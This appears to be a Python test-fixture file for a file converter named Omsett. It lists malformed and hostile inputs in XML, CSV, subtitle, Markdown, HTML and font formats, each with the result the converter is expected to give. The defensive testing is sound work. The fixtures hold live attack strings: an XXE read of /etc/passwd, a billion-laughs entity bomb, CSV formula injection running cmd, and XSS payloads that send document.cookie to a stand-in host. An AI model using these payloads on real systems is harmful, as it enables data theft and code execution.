    b'title = "People"\nnote = "never closed\n',
    "A quoted value with no closing quote.",
    "toml",
    node="fails",
    note="This file is not valid TOML",
    group=G,
)

xml_entities = b'<!ENTITY a0 "aaaaaaaaaa">'
for i in range(1, 9):
    xml_entities += b'<!ENTITY a%d "%s">' % (i, (b"&a%d;" % (i - 1)) * 10)
trap(
    "entity-bomb.xml",
    b'<?xml version="1.0"?>\n<!DOCTYPE l [' + xml_entities + b"]>\n<l>&a8;</l>\n",
    'The "billion laughs" in XML: eight shorthands, each standing for ten of the one before, '
    "a gigabyte if written out in full. The shorthand is left as written, not expanded.",
    "xml",
    node="succeeds",
    absent="aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa",
    group=G,
)
trap(
    "reads-a-local-file.xml",
    b'<?xml version="1.0"?>\n<!DOCTYPE l [<!ENTITY x SYSTEM "file:///etc/passwd">]>\n<l>&x;</l>\n',
    "Asks the reader to fetch a file from the computer and paste it into the document. A file "
    "that names anything outside itself is refused outright.",
    "xml",
    node="fails",
    note="This file is not valid XML",
    group=G,
)
trap(
    "wrong-closing-tag.xml",
    b"<people><person><name>Ada</person></people>\n",
    "A tag closed by a different tag. A forgiving reader guesses what was meant and returns "
    "something; this is refused.",
    "xml",
    node="fails",
    note="This file is not valid XML",
    group=G,
)
trap(
    "two-documents.xml",
    b"<people><name>Ada</name></people>\n<people><name>Grace</name></people>\n",
    "Two outermost tags where a document has exactly one.",
    "xml",
    node="fails",
    note="This file is not valid XML",
    group=G,
)
trap(
    "web-page.xml",
    b"<!DOCTYPE html>\n<html><head><title>x</title></head><body><p>Hello<br>there</body></html>\n",
    "A web page with an .xml name. It begins with a tag, as XML does, and is not data: it is "
    "converted as the web page it is.",
    "html",
    node="succeeds",
    mismatch=True,
    group=G,
)

trap(
    "quote-never-closed.csv",
    b'id,name,note\n1,Ada,"wrote the first program\n2,Grace,found the first bug\n',
    "A quoted cell with no closing quote, which swallows the rest of the file. Refused, not "
    "returned as one enormous cell.",
    "csv",
    node="fails",
    note="A quoted value in this table is never closed",
    group=G,
)
trap(
    "spreadsheet-formulas.csv",
    b'name,amount\nAda,"=HYPERLINK(""http://elsewhere.example/?""&A1,""Click"")"\n'
    b"Grace,=cmd|' /C calc'!A0\nKatherine,@SUM(1+1)\n",
    "Cells a spreadsheet program would run as formulas when the file is opened. To Omsett "
    "they are text and are carried across unchanged.",
    "csv",
    node="succeeds",
    group=G,
)
trap(
    "picture-named.csv",
    GOOD,
    "A PNG with a .csv name. A name settles which kind of text a file is, never whether it is "
    "text.",
    "png",
    node="succeeds",
    mismatch=True,
    group=G,
)
trap(
    "table-named.png",
    b"id,name\n1,Ada\n2,Grace\n",
    "A table with a .png name. It is not a picture, and with a name that says it is not data "
    "it is not offered as data.",
    "unknown",
    group=G,
)
trap(
    "latin-1.csv",
    "id,name\n1,Zoë\n2,Renée\n".encode("latin-1"),
    "A table saved in an older encoding, where an accented letter is a single byte that is "
    "not valid UTF-8. Guessing the encoding would risk garbling every name in it.",
    "unknown",
    group=G,
)
trap(
    "notes.txt",
    b"Shopping, Thursday\nmilk, eggs\nbread: two loaves\n",
    "Ordinary notes that happen to have commas and colons in them. A .txt name says they are "
    "not a table: they are plain text, and are read as that.",
    "txt", node="succeeds",
    group=G,
)

# --- subtitles: SRT, WebVTT, ASS, SSA, TTML, LRC, SBV, SAMI, MicroDVD -----------------------------
# Text again, read by Omsett's own readers. What goes wrong here: times that are not times, a
# small file that asks to become a large one, markup that hopes to be run somewhere later, one
# format wearing another's name, and input shaped to make a careless reader take hours over it.
# Each is converted to SRT (an SRT file, to WebVTT).
G = "subtitles"
NOT = "This file is not valid %s"
NONE = "This file has no subtitles in it"
BACKWARDS = "A subtitle in this file ends before it starts"
TOO_MANY = "This file holds more subtitles than Omsett will convert"
SRT_GOOD = b"1\n00:00:01,000 --> 00:00:04,000\nDrop a file.\n\n2\n00:00:04,500 --> 00:00:07,250\nPick a format.\n"


def sub(name, data, why, detect, **more):
    trap(name, data, why, detect, group=G, **more)


# SRT
sub(
    "truncated.srt",
    SRT_GOOD + b"\n3\n00:00:08,000 --> 00:0",
    "An SRT file that stops in the middle of a time, as a download cut short does.",
    "srt", node="fails", note=NOT % "SRT",
)
sub(
    "ends-before-it-starts.srt",
    b"1\n00:00:09,000 --> 00:00:02,000\nShown for minus seven seconds.\n",
    "A subtitle whose end comes before its start. Written out as it is, it would never be shown.",
    "srt", node="fails", note=BACKWARDS,
)
sub(
    "impossible-time.srt",
    SRT_GOOD + b"\n3\n00:00:08,000 --> 99999999999999999999:75:99,000\nWhen?\n",
    "A time with twenty digits of hours, seventy-five minutes and ninety-nine seconds.",
    "srt", node="fails", note=NOT % "SRT",
)
sub(
    "no-words.srt",
    b"1\n00:00:01,000 --> 00:00:04,000\n\n2\n00:00:04,500 --> 00:00:07,250\n<i></i>\n",
    "Times with nothing to say at any of them. There is nothing to convert.",
    "srt", node="fails", note=NONE,
)
sub(
    "script-in-subtitles.srt",
    b'1\n00:00:01,000 --> 00:00:04,000\n<script>fetch("http://elsewhere.example/"+document.cookie)</script>'
    b'<img src=x onerror=alert(1)>Hello\n\n2\n00:00:05,000 --> 00:00:06,000\n'
    b'<a href="javascript:alert(2)">there</a>\n',
    "Subtitles carrying a script, a picture that runs code when it fails to load, and a link "
    "that runs code. Tags are not carried across, so none of the three survives as a tag.",
    "srt", node="succeeds", absent="onerror",
)
sub(
    "tag-inside-a-tag.srt",
    b"1\n00:00:01,000 --> 00:00:04,000\n<scr<script>ipt>alert(1)</scr</script>ipt>\n",
    "A tag split in two with another tag in the gap, so that removing tags puts one together. "
    "What is left is written as text, with its angle brackets spelled out.",
    "srt", node="succeeds", absent="<script",
)
sub(
    "words-before-any-time.srt",
    b"1\n00:00:01,000 --> 00:00:04,000\nFine.\n\n2\nNo time here, only words\n\n00:00:05,000 -> 00:00:06,000\nA one-dash arrow.\n",
    "A subtitle with no time, and one whose arrow is misspelled. Neither can be told from "
    "words that belong to the subtitle above, so that is what they become.",
    "srt", node="succeeds",
)
sub(
    "arrow-in-the-wrong-place.srt",
    b"1\nHello\nthere\n00:00:01,000 --> 00:00:04,000\n",
    "The time comes after the words it belongs to.",
    "unknown",
)
sub(
    "picture-named.srt",
    GOOD,
    "A PNG with an .srt name.",
    "png", node="succeeds", mismatch=True,
)
sub(
    "subtitles-named.txt",
    SRT_GOOD,
    "Sound SRT subtitles in a file named .txt. Subtitles are known by how they read, so the "
    "name does not hide them.",
    "srt", node="succeeds", mismatch=True,
)
sub(
    "latin-1.srt",
    "1\n00:00:01,000 --> 00:00:04,000\nZoë déjà vu\n".encode("latin-1"),
    "Subtitles saved in an older encoding. Guessing which would risk garbling every accent.",
    "unknown",
)
sub(
    "utf-16.srt",
    b"\xff\xfe" + "1\n00:00:01,000 --> 00:00:04,000\nHello\n".encode("utf-16-le"),
    "Subtitles saved as UTF-16, two bytes to a letter, which Omsett does not read.",
    "unknown",
)
sub(
    "nothing-inside.srt",
    b"",
    "A file with a subtitle name and no bytes at all.",
    "unknown",
)
sub(
    "zero-bytes-inside.srt",
    b"1\n00:00:01,000 --> 00:00:04,000\nHel\x00lo\x00\x00\n",
    "Subtitles with zero bytes among the words, which no text file holds.",
    "unknown",
)

# WebVTT
VTT_GOOD = b"WEBVTT\n\n00:00:01.000 --> 00:00:04.000\nDrop a file.\n"
sub(
    "truncated.vtt",
    VTT_GOOD + b"\n00:00:04.500 --> 00:00:0",
    "A WebVTT file that stops in the middle of a time.",
    "vtt", node="fails", note=NOT % "WebVTT",
)
sub(
    "no-heading.vtt",
    b"00:00:01.000 --> 00:00:04.000\nDrop a file.\n",
    "WebVTT must open with the word WEBVTT. Without it this reads as SRT, which is what it is "
    "converted as, and the card says the name and the contents disagree.",
    "srt", node="succeeds", mismatch=True,
)
sub(
    "almost-the-heading.vtt",
    b"WEBVTTX\n\n00:00:01.000 --> 00:00:04.000\nDrop a file.\n",
    "The opening word with one letter too many.",
    "unknown",
)
sub(
    "ninety-minutes-past.vtt",
    VTT_GOOD + b"\n00:90:00.000 --> 00:91:00.000\nMinutes stop at fifty-nine.\n",
    "A time of ninety minutes past the hour.",
    "vtt", node="fails", note=NOT % "WebVTT",
)
sub(
    "words-with-no-time.vtt",
    VTT_GOOD + b"\nA paragraph that belongs to no time at all.\n",
    "A block of words with no time above it. WebVTT does not allow one, and a reader that "
    "skipped it would be throwing text away without saying so.",
    "vtt", node="fails", note=NOT % "WebVTT",
)
sub(
    "escaped-twice.vtt",
    b"WEBVTT\n\n00:00:01.000 --> 00:00:04.000\n&amp;lt;script&amp;gt;alert(1)&amp;lt;/script&amp;gt;\n",
    "A script tag escaped twice over, hoping to be unescaped twice and come out as a tag. It "
    "is unescaped once, and stays text.",
    "vtt", node="succeeds", absent="<script",
)
sub(
    "only-notes.vtt",
    b"WEBVTT\n\nNOTE\n00:00:01.000 --> 00:00:04.000\nThis is inside a note.\n\nSTYLE\n::cue { color: red }\n",
    "A file whose only subtitle is inside a note, where it is a remark and not a subtitle.",
    "vtt", node="fails", note=NONE,
)

# ASS
ASS_HEAD = (
    b"[Script Info]\nScriptType: v4.00+\n\n[V4+ Styles]\n"
    b"Format: Name, Fontname, Fontsize\nStyle: Default,Arial,16\n\n[Events]\n"
    b"Format: Layer, Start, End, Style, Name, MarginL, MarginR, MarginV, Effect, Text\n"
)
ASS_LINE = b"Dialogue: 0,0:00:01.00,0:00:04.00,Default,,0,0,0,,Drop a file.\n"
sub(
    "truncated.ass",
    ASS_HEAD + ASS_LINE + b"Dialogue: 0,0:00:04.50,0:00:0",
    "An ASS file that stops in the middle of a line, before its words.",
    "ass", node="fails", note=NOT % "ASS",
)
sub(
    "braces-never-closed.ass",
    ASS_HEAD + b"Dialogue: 0,0:00:01.00,0:00:04.00,Default,,0,0,0,," + b"{" * 200_000 + b"\n",
    "Two hundred thousand opening braces and no closing one. A reader that looks for the "
    "partner of each would look two hundred thousand times through the same line.",
    "ass", node="succeeds",
)
sub(
    "no-events.ass",
    b"[Script Info]\nTitle: Styles and nothing else\nScriptType: v4.00+\n\n[V4+ Styles]\nStyle: Default,Arial,16\n",
    "A heading and styles, and no section of subtitles.",
    "ass", node="fails", note=NOT % "ASS",
)
sub(
    "columns-lie.ass",
    b"[Script Info]\n\n[Events]\nFormat: Text, Start, End\n"
    b"Dialogue: Hello, said the spider, to the fly,0:00:01.00,0:00:04.00\n",
    "The file says the words are the first column. They may hold commas, so they can only be "
    "the last; read as told, the times would be found inside the sentence.",
    "ass", node="fails", note=NOT % "ASS",
)
sub(
    "a-thousand-columns.ass",
    b"[Script Info]\n\n[Events]\nFormat: " + b"Layer, " * 1000 + b"Start, End, Text\n"
    + b"Dialogue: " + b"0," * 1000 + b"0:00:01.00,0:00:04.00,Hello\n",
    "A line said to have a thousand and three columns.",
    "ass", node="fails", note=NOT % "ASS",
)
sub(
    "only-drawings.ass",
    ASS_HEAD + b"Dialogue: 0,0:00:01.00,0:00:04.00,Default,,0,0,0,,{\\p1}m 0 0 l 100 0 100 100 0 100\n",
    "Every line is a drawing, not words. Written as text it would be a row of numbers.",
    "ass", node="fails", note=NONE,
)
sub(
    "times-are-words.ass",
    ASS_HEAD + b"Dialogue: 0,yesterday,tomorrow,Default,,0,0,0,,When?\n",
    "Words where the start and end times belong.",
    "ass", node="fails", note=NOT % "ASS",
)
sub(
    "heading-only.toml",
    b"[Script Info]\ntitle = \"x\"\n",
    "A file with a .toml name that opens with the heading every ASS file opens with. It is "
    "taken for ASS, found to have no subtitles section, and refused.",
    "ass", node="fails", note=NOT % "ASS", mismatch=True,
)

# SSA
SSA_HEAD = (
    b"[Script Info]\nScriptType: v4.00\n\n[V4 Styles]\nStyle: Default,Arial,16\n\n[Events]\n"
    b"Format: Marked, Start, End, Style, Name, MarginL, MarginR, MarginV, Effect, Text\n"
)
sub(
    "truncated.ssa",
    SSA_HEAD + b"Dialogue: Marked=0,0:00:01.00,0:00:04.00,Default,,0,0,0,,Fine.\nDialogue: Marked=0,0:00:0",
    "An SSA file that stops in the middle of a line.",
    "ssa", node="fails", note=NOT % "SSA",
)
sub(
    "ends-before-it-starts.ssa",
    SSA_HEAD + b"Dialogue: Marked=0,0:00:09.00,0:00:02.00,Default,,0,0,0,,Backwards.\n",
    "A line whose end comes before its start.",
    "ssa", node="fails", note=BACKWARDS,
)
sub(
    "newer-than-it-says.ssa",
    ASS_HEAD + ASS_LINE,
    "An ASS file with an .ssa name. The two differ in their headings, and the headings win.",
    "ass", node="succeeds", mismatch=True,
)
sub(
    "no-columns-named.ssa",
    b"[Script Info]\nScriptType: v4.00\n\n[Events]\nDialogue: Marked=0,0:00:01.00,0:00:04.00,Default,,0,0,0,,Words, with a comma.\n",
    "Valid, but the line naming the columns is missing. The usual order is assumed.",
    "ssa", node="succeeds",
)

# SBV
SBV_GOOD = b"0:00:01.000,0:00:04.000\nDrop a file.\n"
sub(
    "truncated.sbv",
    SBV_GOOD + b"\n0:00:04.500,0:00:0",
    "An SBV file that stops in the middle of a time.",
    "sbv", node="fails", note=NOT % "SBV",
)
sub(
    "ends-before-it-starts.sbv",
    b"0:00:09.000,0:00:02.000\nBackwards.\n",
    "A caption whose end comes before its start.",
    "sbv", node="fails", note=BACKWARDS,
)
sub(
    "captions-named.csv",
    SBV_GOOD + b"\n0:00:04.500,0:00:07.250\nPick a format.\n",
    "SBV captions with a .csv name. The first line has a comma in it, as a table's would, and "
    "is two times all the same.",
    "sbv", node="succeeds", mismatch=True,
)
sub(
    "table-named.sbv",
    b"start,end,words\n1,4,Drop a file\n",
    "A table with an .sbv name. It does not read as captions, and its name says it is not a "
    "table.",
    "unknown",
)

# LRC
sub(
    "truncated.lrc",
    b"[00:01.00]Drop a file\n[00:04.5",
    "A lyrics file that stops in the middle of a time.",
    "lrc", node="fails", note=NOT % "LRC",
)
sub(
    "lyrics-bomb.lrc",
    b"[0:00]" * 20_000 + b"la " * 700 + b"\n",
    "One line of lyrics with twenty thousand times in front of it, which asks for the line to "
    "be written out twenty thousand times: 120 KB that would become 40 MB.",
    "lrc", node="fails", note=TOO_MANY,
)
sub(
    "times-and-no-words.lrc",
    b"[00:01.00]\n[00:04.50]\n[00:07.25]<00:08.00>\n",
    "Times with no lyrics at any of them.",
    "lrc", node="fails", note=NONE,
)
sub(
    "no-times.lrc",
    b"[ti:A song]\n[ar:Someone]\n[al:Somewhere]\n",
    "A title, an artist and an album, and not one timed line.",
    "unknown",
)
sub(
    "ninety-nine-seconds.lrc",
    b"[00:99.00]Seconds stop at fifty-nine\n",
    "A time of ninety-nine seconds past the minute.",
    "unknown",
)
sub(
    "list-named.lrc",
    b"[1, 2, 3]\n",
    "A JSON list with an .lrc name. Both open with a square bracket.",
    "json", node="succeeds", mismatch=True,
)
sub(
    "words-between-the-lines.lrc",
    b"[00:01.00]Drop a file\nthis line has no time\n[00:04.50]Pick a format\n",
    "A line with no time among lines that have one.",
    "lrc", node="fails", note=NOT % "LRC",
)

# MicroDVD
sub(
    "truncated.sub",
    b"{25}{100}Drop a file.\n{113}{18",
    "A MicroDVD file that stops in the middle of a frame number.",
    "microdvd", node="fails", note=NOT % "MicroDVD",
)
sub(
    "no-frames-a-second.sub",
    b"{1}{1}0\n{25}{100}Drop a file.\n",
    "The file says the video plays at no frames a second, which would put every subtitle at "
    "infinity.",
    "microdvd", node="fails", note=NOT % "MicroDVD",
)
sub(
    "ends-before-it-starts.sub",
    b"{100}{25}Backwards.\n",
    "A subtitle that ends seventy-five frames before it starts.",
    "microdvd", node="fails", note=BACKWARDS,
)
sub(
    "frame-beyond-counting.sub",
    b"{25}{100}Drop a file.\n{99999999999999999999}{999999999999999999999}Later.\n",
    "A frame number of twenty digits: a film some billions of years long.",
    "microdvd", node="fails", note=NOT % "MicroDVD",
)
sub(
    "object-named.sub",
    b'{"1": "one", "2": "two"}\n',
    "A JSON object with a .sub name. Both open with a brace.",
    "json", node="succeeds", mismatch=True,
)
sub(
    "dvd-subtitles.sub",
    b"\x00\x00\x01\xba\x44\x00\x04\x00\x04\x01\x01\x89\xc3\xf8" + bytes(range(256)) * 8,
    "The other kind of .sub file: pictures of subtitles copied from a DVD, not text. There are "
    "no words in it to convert.",
    "unregistered",
)

# TTML
TT = b'<?xml version="1.0" encoding="UTF-8"?>\n<tt xmlns="http://www.w3.org/ns/ttml">\n<body><div>\n'
TT_GOOD = b'<p begin="00:00:01.000" end="00:00:04.000">Drop a file.</p>\n'
TT_END = b"</div></body>\n</tt>\n"
sub(
    "truncated.ttml",
    TT + TT_GOOD + b'<p begin="00:00:04.500" end="00:0',
    "A TTML file that stops in the middle of a tag.",
    "ttml", node="fails", note=NOT % "TTML",
)
sub(
    "entity-bomb.ttml",
    b'<?xml version="1.0"?>\n<!DOCTYPE tt [' + xml_entities + b"]>\n"
    b'<tt xmlns="http://www.w3.org/ns/ttml"><body><div><p begin="1s" end="2s">&a8;</p></div></body></tt>\n',
    'The "billion laughs" as a subtitle: one line that stands for a gigabyte of the letter a. '
    "The shorthand is left as written, not expanded.",
    "ttml", node="succeeds", absent="aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa",
)
sub(
    "reads-a-local-file.ttml",
    b'<?xml version="1.0"?>\n<!DOCTYPE tt [<!ENTITY x SYSTEM "file:///etc/passwd">]>\n'
    b'<tt xmlns="http://www.w3.org/ns/ttml"><body><div><p begin="1s" end="2s">&x;</p></div></body></tt>\n',
    "Asks the reader to fetch a file from the computer and show it as a subtitle. A file that "
    "names anything outside itself is refused outright.",
    "ttml", node="fails", note=NOT % "TTML",
)
sub(
    "nested-ten-thousand-deep.ttml",
    TT + b'<p begin="1s" end="2s">' + b"<span>" * 10_000 + b"deep" + b"</span>" * 10_000 + b"</p>\n" + TT_END,
    "One subtitle inside ten thousand tags, each inside the last: enough to exhaust a reader "
    "that goes one level deeper for every tag.",
    "ttml", node="fails", note=NOT % "TTML",
)
sub(
    "time-is-a-word.ttml",
    TT + b'<p begin="soon" end="later">When?</p>\n' + TT_END,
    "Words where the start and end times belong.",
    "ttml", node="fails", note=NOT % "TTML",
)
sub(
    "no-frames-a-second.ttml",
    b'<tt xmlns="http://www.w3.org/ns/ttml" xmlns:ttp="http://www.w3.org/ns/ttml#parameter" ttp:frameRate="0">'
    b'<body><div><p begin="00:00:01:12" end="00:00:02:00">Divided by nothing.</p></div></body></tt>\n',
    "Times counted in frames, in a file that says there are no frames in a second.",
    "ttml", node="fails", note=NOT % "TTML",
)
sub(
    "no-times.ttml",
    TT + b"<p>Never shown.</p>\n<p>Nor this.</p>\n" + TT_END,
    "Paragraphs with no time on any of them.",
    "ttml", node="fails", note=NONE,
)
sub(
    "ends-before-it-starts.ttml",
    TT + b'<p begin="9s" end="2s">Backwards.</p>\n' + TT_END,
    "A subtitle whose end comes before its start.",
    "ttml", node="fails", note=BACKWARDS,
)
sub(
    "subtitles-in-a-comment.ttml",
    b'<?xml version="1.0"?>\n<!-- <tt xmlns="http://www.w3.org/ns/ttml"> -->\n<people><name>Ada</name></people>\n',
    "Ordinary XML with a .ttml name, and a comment that mentions the tag TTML begins with. A "
    "comment is not a tag: this is data, and is converted as data.",
    "xml", node="succeeds", mismatch=True,
)
sub(
    "subtitles-named.xml",
    TT + TT_GOOD + TT_END,
    "Sound TTML subtitles with an .xml name. They are XML, and they are subtitles first.",
    "ttml", node="succeeds", mismatch=True,
)

# SAMI
SAMI_GOOD = b"<SAMI>\n<BODY>\n<SYNC Start=1000><P Class=ENCC>Drop a file.\n<SYNC Start=4000><P Class=ENCC>&nbsp;\n"
sub(
    "truncated.smi",
    SAMI_GOOD + b"<SYNC Start=4500><P Class=ENCC>Pick a format.\n<SYNC Start=72",
    "A SAMI file that stops in the middle of a tag. Nothing in the format marks where it "
    "should end, so the subtitles that are whole are kept and the broken tag is dropped.",
    "smi", node="succeeds", absent="SYNC",
)
sub(
    "no-subtitles.smi",
    b"<SAMI>\n<HEAD><TITLE>Empty</TITLE></HEAD>\n<BODY>\n</BODY>\n</SAMI>\n",
    "A complete SAMI file with nothing in its body.",
    "smi", node="fails", note=NONE,
)
sub(
    "script-in-captions.smi",
    b"<SAMI>\n<BODY>\n<SYNC Start=1000><P Class=ENCC onmouseover=alert(1)>"
    b"<script>alert(document.cookie)</script><iframe src=//elsewhere.example></iframe>Hello\n"
    b"<SYNC Start=4000><P Class=ENCC>&nbsp;\n</BODY>\n</SAMI>\n",
    "SAMI is written like a web page, and this one carries a script, a frame from another "
    "site, and a paragraph that runs code when pointed at. None is carried across.",
    "smi", node="succeeds", absent="iframe",
)
sub(
    "comments-never-closed.smi",
    SAMI_GOOD + b"<!--" * 50_000 + b"\n",
    "Fifty thousand comments opened and none closed, after the subtitles. Everything from the "
    "first of them on is a comment.",
    "smi", node="succeeds", absent="<!--",
)
sub(
    "time-beyond-counting.smi",
    b"<SAMI>\n<BODY>\n<SYNC Start=99999999999999999999><P>Some billions of years in.\n</BODY>\n</SAMI>\n",
    "A subtitle said to start at a time twenty digits long.",
    "smi", node="fails", note=NONE,
)
sub(
    "web-page-named.smi",
    b"<!DOCTYPE html>\n<html><body><p>Hello</p></body></html>\n",
    "A web page with a .smi name. SAMI looks like one, and is not one.",
    "html", node="succeeds", mismatch=True,
)

# --- text: Markdown and HTML ----------------------------------------------------------------------
# Both can carry things that run when the result is opened: scripts, handlers, links that are
# code, pages loaded from elsewhere. Both can be nested without limit. And Markdown has no
# invalid form at all, so the question for it is never "is this valid" but "what did it let
# through". Each is converted to the other.
G = "text"
NO_TEXT = "This file has no text in it to convert"
TOO_DEEP = "This file is nested too deeply to convert"


def text(name, data, why, detect, **more):
    trap(name, data, why, detect, group=G, **more)


text(
    "script-in-markdown.md",
    b"# Notes\n\nHello.\n\n<script>fetch('http://elsewhere.example/'+document.cookie)</script>\n\n"
    b"<img src=x onerror=\"alert(1)\">\n\n<svg onload=alert(2)></svg>\n\n<b onmouseover=alert(3)>bold</b>\n",
    "Markdown may hold HTML, and this holds a script, a picture and a drawing that run code "
    "when they load, and a word that runs code when pointed at. The words are kept; nothing "
    "that could run is.",
    "md", node="succeeds", absent="alert(",
)
text(
    "links-that-are-code.md",
    b"# Links\n\n[click me](javascript:alert(1)) and [me](JaVaScRiPt:alert(2)) and "
    b"[me too](&#106;avascript:alert(3)) and ![a picture](javascript:alert(4)) and "
    b"[a page](data:text/html;base64,PHNjcmlwdD5hbGVydCg1KTwvc2NyaXB0Pg==) and "
    b"<a href=\"vbscript:alert(6)\">an old one</a>.\n",
    "Six links that run code when followed, spelled six ways. Each keeps its words and "
    "loses its address.",
    "md", node="succeeds", absent="alert(",
)
text(
    "title-breaks-out.md",
    b"# </title><script>alert(1)</script><title>\n\nWords.\n",
    "A heading written to close the page's title early and start a script after it.",
    "md", node="succeeds", absent="<script",
)
text(
    "page-takes-over.md",
    b"# Welcome\n\n<meta http-equiv=\"refresh\" content=\"0;url=http://elsewhere.example/\">\n\n"
    b"<base href=\"http://elsewhere.example/\">\n\n<link rel=\"stylesheet\" href=\"http://elsewhere.example/x.css\">\n\n"
    b"<form action=\"http://elsewhere.example/steal\"><input name=\"password\"><button>Sign in</button></form>\n\n"
    b"<iframe src=\"http://elsewhere.example/\"></iframe>\n\n<object data=\"http://elsewhere.example/x.swf\"></object>\n",
    "HTML inside Markdown that would send the reader to another site, load its styles, frame "
    "it, and post a password to it. None of it is written to the page.",
    "md", node="succeeds", absent="elsewhere.example",
)
text(
    "quotes-ten-thousand-deep.md",
    b">" * 10_000 + b" deep\n",
    "One word inside ten thousand quotations, each inside the last.",
    "md", node="fails", note=TOO_DEEP,
)
text(
    "lists-a-thousand-deep.md",
    b"".join(b" " * (2 * i) + b"- level\n" for i in range(1000)),
    "A list inside a list, a thousand times over. Read in full it takes most of a minute; it "
    "is refused before reading starts.",
    "md", node="fails", note=TOO_DEEP,
)
text(
    "brackets-never-closed.md",
    b"[" * 50_000 + b"\n",
    "Fifty thousand opening brackets. Each could begin a link, and none does.",
    "md", node="succeeds",
)
text(
    "emphasis-never-closed.md",
    b"*a _b " * 20_000 + b"\n",
    "Forty thousand marks that open emphasis and none that closes it.",
    "md", node="succeeds",
)
text(
    "truncated.md",
    b"# Report\n\n| Name | Born |\n| ---- | --\n\n```js\nconst unfinished = [1, 2,\n\nSee [the rest](http",
    "Markdown that stops mid-table, mid-code and mid-link. Markdown has no invalid form, so "
    "this converts as far as it goes.",
    "md", node="succeeds",
)
text(
    "only-a-comment.md",
    b"<!-- nothing to see -->\n\n<!-- nor here -->\n",
    "Markdown holding comments and no words.",
    "md", node="fails", note=NO_TEXT,
)
text(
    "picture-named.md",
    GOOD,
    "A PNG with an .md name. A name can say that text is Markdown; it cannot make text of a "
    "picture.",
    "png", node="succeeds", mismatch=True,
)
text(
    "latin-1.md",
    "# Résumé\n\nZoë, déjà vu.\n".encode("latin-1"),
    "Markdown saved in an older encoding.",
    "unknown",
)
text(
    "zero-bytes-inside.md",
    b"# Title\n\nHel\x00lo\x00\n",
    "Markdown with zero bytes among the words, which no text file holds.",
    "unknown",
)
text(
    "nothing-inside.md",
    b"",
    "A file with a Markdown name and no bytes at all.",
    "unknown",
)

text(
    "truncated.html",
    b"<!doctype html>\n<html><body><h1>Report</h1><p>The first paragraph.</p><table><tr><td>cell</td><td cla",
    "A web page that stops in the middle of a tag. Browsers show what there is, and so does "
    "this: the words that arrived are kept.",
    "html", node="succeeds", absent="cla",
)
text(
    "nested-ten-thousand-deep.html",
    b"<!doctype html>\n<html><body>" + b"<div>" * 10_000 + b"deep" + b"</div>" * 10_000 + b"</body></html>\n",
    "One word inside ten thousand boxes, each inside the last: enough to exhaust a reader "
    "that goes one level deeper for every tag.",
    "html", node="fails", note=TOO_DEEP,
)
text(
    "nothing-but-scripts.html",
    b"<!doctype html>\n<html><head><script>track()</script><style>body{display:none}</style></head>"
    b"<body><script>document.write('<h1>Hello</h1>')</script><noscript>Turn on JavaScript</noscript></body></html>\n",
    "A page whose words are all written by a script when it runs. Nothing here runs, so there "
    "are no words.",
    "html", node="fails", note=NO_TEXT,
)
text(
    "everything-that-runs.html",
    b"<!doctype html>\n<html><body onload=\"alert(1)\"><h1 onclick=\"alert(2)\">Title</h1>"
    b"<p><a href=\"javascript:alert(3)\">a link</a> <img src=\"x\" onerror=\"alert(4)\" alt=\"a picture\">"
    b"<svg><script>alert(5)</script></svg><math><maction actiontype=\"statusline#alert(6)\">x</maction></math>"
    b"<iframe srcdoc=\"<script>alert(7)</script>\"></iframe><embed src=\"javascript:alert(8)\">"
    b"<a href=\" &#14; javascript:alert(9)\">another</a></p></body></html>\n",
    "A page with code in nine places a browser would run it from. The Markdown keeps the "
    "heading, the link's words and the picture's description.",
    "html", node="succeeds", absent="alert(",
)
text(
    "hidden-words.html",
    b"<!doctype html>\n<html><head><title>NOT-CONTENT-1</title><style>.x::after{content:'NOT-CONTENT-2'}</style></head>"
    b"<body><p>Shown.</p><template><p>NOT-CONTENT-3</p></template><script type=\"application/json\">{\"k\":\"NOT-CONTENT-4\"}</script></body></html>\n",
    "Text in a page's title, styles, template and embedded data: none of it is what the page "
    "says to a reader, and none of it is written out as if it were.",
    "html", node="succeeds", absent="NOT-CONTENT",
)
text(
    "doctype-and-nothing-else.html",
    b"<!doctype html>\n",
    "The line that opens a web page, and no page.",
    "html", node="fails", note=NO_TEXT,
)
text(
    "a-hundred-thousand-attributes.html",
    b"<!doctype html>\n<html><body><p " + b"".join(b"a%d=1 " % i for i in range(100_000)) + b">Words.</p></body></html>\n",
    "One paragraph with a hundred thousand attributes on it.",
    "html", node="succeeds", absent="a99999",
)
text(
    "comments-never-closed.html",
    b"<!doctype html>\n<html><body><p>Words.</p>" + b"<!--" * 50_000 + b"\n",
    "Fifty thousand comments opened and none closed, after the words.",
    "html", node="succeeds", absent="<!--",
)
text(
    "page-named.json",
    b"<!doctype html>\n<html><body><h1>Not data</h1><p>A page.</p></body></html>\n",
    "A web page with a .json name.",
    "html", node="succeeds", mismatch=True,
)
text(
    "piece-of-a-page.html",
    b"<h1>No page around it</h1>\n<p>A heading and a paragraph, with no html or body tag.</p>\n",
    "A piece of a page with nothing around it. Unnamed it would read as XML; its name says "
    "what it is.",
    "html", node="succeeds",
)
text(
    "utf-16.html",
    b"\xff\xfe" + "<!doctype html>\n<html><body><p>Hello</p></body></html>\n".encode("utf-16-le"),
    "A web page saved as UTF-16, two bytes to a letter, which Omsett does not read.",
    "unknown",
)

# --- fonts: TTF, OTF, WOFF, WOFF2 -----------------------------------------------------------------
# A font is a list of tables, each with a place, a length and a checksum, and a web font packs
# those tables smaller. What goes wrong: the list points outside the file or at itself, a
# packed table unpacks to far more than it said, a byte is changed and the checksum is not,
# and files that open like a font and hold nothing a font needs. Each is converted to WOFF (a
# WOFF, to TTF).
G = "fonts"
NOT_FONT = "This file is not a valid %s font"
DAMAGED = "This font is damaged: part of it does not match its own checksum"
TOO_BIG = "This font is too large to convert"


def sample(path):
    with open(os.path.join(FIXTURES, path), "rb") as f:
        return f.read()


TTF, OTF, WOFF_, WOFF2_ = sample("ttf/sample.ttf"), sample("otf/sample.otf"), sample("woff/sample.woff"), sample("woff2/sample.woff2")


def font_sum(data: bytes) -> int:
    data += b"\0" * (-len(data) % 4)
    return sum(struct.unpack(">%dI" % (len(data) // 4), data)) & 0xFFFFFFFF


def tables_of(font: bytes):
    count = struct.unpack(">H", font[4:6])[0]
    found = []
    for i in range(count):
        tag, _, offset, length = struct.unpack(">4sIII", font[12 + 16 * i : 28 + 16 * i])
        found.append((tag, font[offset : offset + length]))
    return found


def sfnt(tables, flavor=b"\x00\x01\x00\x00") -> bytes:
